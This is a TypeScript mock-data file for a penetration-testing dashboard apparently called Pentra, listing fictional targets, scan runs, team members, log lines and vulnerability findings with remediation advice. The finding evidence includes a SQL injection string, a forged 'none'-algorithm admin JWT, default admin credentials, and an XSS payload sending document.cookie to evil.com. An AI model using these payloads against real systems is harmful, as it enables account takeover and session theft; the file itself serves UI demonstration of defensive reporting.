// ── Mock data for Pentra UI ──

export type Severity = 'critical' | 'high' | 'medium' | 'low' | 'info';
export type ScanStatus = 'running' | 'done' | 'failed' | 'queued';

export interface Target {
  id: string;
  name: string;
  type: 'web_app' | 'ip_range' | 'api' | 'mobile';
  lastScan: string;
  findings: number;
  status: 'active' | 'idle';
}

export interface Run {
  id: string;
  targetId: string;
  targetName: string;
  status: ScanStatus;
  mode: 'quick' | 'standard' | 'deep';
  started: string;
  duration: string;
  findings: { critical: number; high: number; medium: number; low: number; info: number };
  budget: { spent: number; max: number };
  phases: { name: string; state: 'done' | 'active' | 'pending' }[];
}

export interface Finding {
  id: string;
  runId: string;
  targetName: string;
  title: string;
  severity: Severity;
  cwe: string;
  description: string;
  evidence: string;
  remediation: string;
  hes: { score: number; strength: 'High' | 'Moderate' | 'Low'; sources: number; decision: string };
}

export interface Member {
  name: string;
  email: string;
  role: 'Admin' | 'Member' | 'Viewer';
  joined: string;
  initials: string;
}

// ── TARGETS ──
export const targets: Target[] = [
  { id: 't1', name: 'api.acme-corp.com', type: 'web_app', lastScan: '2 hours ago', findings: 12, status: 'active' },
  { id: 't2', name: 'app.acme-corp.com', type: 'web_app', lastScan: '1 day ago', findings: 8, status: 'active' },
  { id: 't3', name: 'admin.acme-corp.com', type: 'web_app', lastScan: '3 days ago', findings: 21, status: 'idle' },
  { id: 't4', name: 'staging.acme-corp.com', type: 'web_app', lastScan: '5 days ago', findings: 3, status: 'idle' },
  { id: 't5', name: '10.0.0.0/24', type: 'ip_range', lastScan: '1 week ago', findings: 2, status: 'idle' },
  { id: 't6', name: 'mobile-api.acme-corp.com', type: 'api', lastScan: 'Never', findings: 0, status: 'idle' },
];

// ── RUNS ──
export const runs: Run[] = [
  {
    id: 'R-1241', targetId: 't1', targetName: 'api.acme-corp.com', status: 'running',
    mode: 'deep', started: '2 hours ago', duration: 'ongoing',
    findings: { critical: 2, high: 4, medium: 3, low: 2, info: 1 },
    budget: { spent: 6.40, max: 10 },
    phases: [
      { name: 'Recon', state: 'done' },
      { name: 'Discovery', state: 'done' },
      { name: 'Exploit', state: 'active' },
      { name: 'Post-Exploit', state: 'pending' },
      { name: 'Report', state: 'pending' },
    ],
  },
  {
    id: 'R-1240', targetId: 't2', targetName: 'app.acme-corp.com', status: 'done',
    mode: 'standard', started: '1 day ago', duration: '42 min',
    findings: { critical: 1, high: 3, medium: 2, low: 1, info: 1 },
    budget: { spent: 4.80, max: 10 },
    phases: [
      { name: 'Recon', state: 'done' },
      { name: 'Discovery', state: 'done' },
      { name: 'Exploit', state: 'done' },
      { name: 'Post-Exploit', state: 'done' },
      { name: 'Report', state: 'done' },
    ],
  },
  {
    id: 'R-1239', targetId: 't3', targetName: 'admin.acme-corp.com', status: 'done',
    mode: 'deep', started: '3 days ago', duration: '1h 18min',
    findings: { critical: 3, high: 6, medium: 8, low: 3, info: 1 },
    budget: { spent: 9.95, max: 10 },
    phases: [
      { name: 'Recon', state: 'done' },
      { name: 'Discovery', state: 'done' },
      { name: 'Exploit', state: 'done' },
      { name: 'Post-Exploit', state: 'done' },
      { name: 'Report', state: 'done' },
    ],
  },
  {
    id: 'R-1238', targetId: 't4', targetName: 'staging.acme-corp.com', status: 'failed',
    mode: 'quick', started: '5 days ago', duration: '8 min',
    findings: { critical: 0, high: 0, medium: 0, low: 0, info: 0 },
    budget: { spent: 0.40, max: 5 },
    phases: [
      { name: 'Recon', state: 'done' },
      { name: 'Discovery', state: 'active' },
      { name: 'Exploit', state: 'pending' },
      { name: 'Post-Exploit', state: 'pending' },
      { name: 'Report', state: 'pending' },
    ],
  },
];

// ── FINDINGS ──
export const findings: Finding[] = [
  {
    id: 'F-901', runId: 'R-1241', targetName: 'api.acme-corp.com',
    title: 'SQL Injection in /api/v2/users',
    severity: 'critical', cwe: 'CWE-89',
    description: 'A SQL injection vulnerability was identified in the `id` parameter of the `/api/v2/users` endpoint. An attacker can exfiltrate the entire users table, including hashed passwords and PII.',
    evidence: "GET /api/v2/users?id=1' OR '1'='1\n\nHTTP/1.1 200 OK\n{\"users\": [{\"id\":1,\"email\":\"admin@acme.com\",\"password_hash\":\"...\"},...]}",
    remediation: 'Use parameterized queries or an ORM. Never interpolate user input directly into SQL strings. Add input validation for the `id` parameter (must be integer).',
    hes: { score: 94, strength: 'High', sources: 12, decision: 'ALLOW' },
  },
  {
    id: 'F-902', runId: 'R-1241', targetName: 'api.acme-corp.com',
    title: 'JWT Algorithm Confusion (none alg)',
    severity: 'critical', cwe: 'CWE-347',
    description: 'The API accepts JWTs signed with the "none" algorithm, allowing an attacker to forge tokens and impersonate any user, including administrators.',
    evidence: 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4ifQ.',
    remediation: 'Explicitly whitelist accepted algorithms (RS256 or ES256). Reject tokens with alg=none. Use a well-maintained JWT library.',
    hes: { score: 91, strength: 'High', sources: 9, decision: 'ALLOW' },
  },
  {
    id: 'F-903', runId: 'R-1241', targetName: 'api.acme-corp.com',
    title: 'BOLA — Access to Other Users\' Orders',
    severity: 'high', cwe: 'CWE-639',
    description: 'The /api/v2/orders/:id endpoint does not verify that the requesting user owns the order. Any authenticated user can read, modify, or cancel any order by cycling the ID.',
    evidence: "GET /api/v2/orders/10041 HTTP/1.1\nAuthorization: Bearer <victim_token>\n\nHTTP/1.1 200 OK — returns victim order data",
    remediation: 'Add ownership checks on every resource endpoint. Verify session user matches resource owner before returning data.',
    hes: { score: 87, strength: 'High', sources: 7, decision: 'ALLOW' },
  },
  {
    id: 'F-904', runId: 'R-1240', targetName: 'app.acme-corp.com',
    title: 'Stored XSS in User Profile Bio',
    severity: 'high', cwe: 'CWE-79',
    description: 'User-supplied HTML in the profile bio field is rendered without sanitization, enabling stored cross-site scripting. An attacker can steal session cookies or perform CSRF attacks.',
    evidence: '<script>fetch("https://evil.com/steal?c="+document.cookie)</script>',
    remediation: 'Sanitize all user-supplied HTML with a library like DOMPurify. Use Content Security Policy. Set HttpOnly flag on session cookies.',
    hes: { score: 82, strength: 'High', sources: 8, decision: 'ALLOW' },
  },
  {
    id: 'F-905', runId: 'R-1239', targetName: 'admin.acme-corp.com',
    title: 'Default Admin Credentials',
    severity: 'critical', cwe: 'CWE-1392',
    description: 'The admin panel at /admin accepts the default credentials admin:admin. This gives full administrative access to the application.',
    evidence: 'POST /admin/login\nusername=admin&password=admin\n\nHTTP/1.1 302 Found — redirects to /admin/dashboard',
    remediation: 'Force password change on first login. Enforce strong password policy. Enable MFA for all admin accounts.',
    hes: { score: 99, strength: 'High', sources: 14, decision: 'ALLOW' },
  },
];

// ── MEMBERS ──
export const members: Member[] = [
  { name: 'Hamjeth Misree', email: 'hamjeth@acme-corp.com', role: 'Admin', joined: '2024-01-15', initials: 'HM' },
  { name: 'Sarah Chen', email: 'sarah@acme-corp.com', role: 'Admin', joined: '2024-02-01', initials: 'SC' },
  { name: 'Marcus Webb', email: 'marcus@acme-corp.com', role: 'Member', joined: '2024-03-10', initials: 'MW' },
  { name: 'Priya Nair', email: 'priya@acme-corp.com', role: 'Member', joined: '2024-04-05', initials: 'PN' },
  { name: 'James O\'Brien', email: 'james@acme-corp.com', role: 'Member', joined: '2024-05-20', initials: 'JO' },
  { name: 'Lucia Torres', email: 'lucia@acme-corp.com', role: 'Viewer', joined: '2024-06-12', initials: 'LT' },
  { name: 'David Kim', email: 'david@acme-corp.com', role: 'Viewer', joined: '2024-07-01', initials: 'DK' },
  { name: 'Aisha Patel', email: 'aisha@acme-corp.com', role: 'Member', joined: '2024-08-14', initials: 'AP' },
  { name: 'Noah Fischer', email: 'noah@acme-corp.com', role: 'Viewer', joined: '2024-09-03', initials: 'NF' },
];

// ── LIVE FEED LOG LINES ──
export const logLines = [
  { ts: '14:22:01', type: 'ok', text: '[recon] DNS enumeration complete — 14 subdomains discovered' },
  { ts: '14:22:15', type: 'ok', text: '[recon] Port scan complete — 3 open ports: 80, 443, 8080' },
  { ts: '14:23:02', type: 'warn', text: '[discovery] Detected outdated nginx/1.18.0 — CVE-2021-23017 applicable' },
  { ts: '14:23:44', type: 'ok', text: '[discovery] Found 23 API endpoints via OpenAPI spec + crawling' },
  { ts: '14:24:11', type: 'crit', text: '[exploit] SQL injection confirmed at /api/v2/users?id= [CRITICAL]' },
  { ts: '14:24:33', type: 'crit', text: '[exploit] JWT none-alg bypass confirmed — admin token forged [CRITICAL]' },
  { ts: '14:25:01', type: 'warn', text: '[exploit] BOLA detected at /api/v2/orders/:id — enumerating scope' },
  { ts: '14:25:44', type: 'ok', text: '[exploit] Testing auth endpoints... 47 of 120 complete' },
];
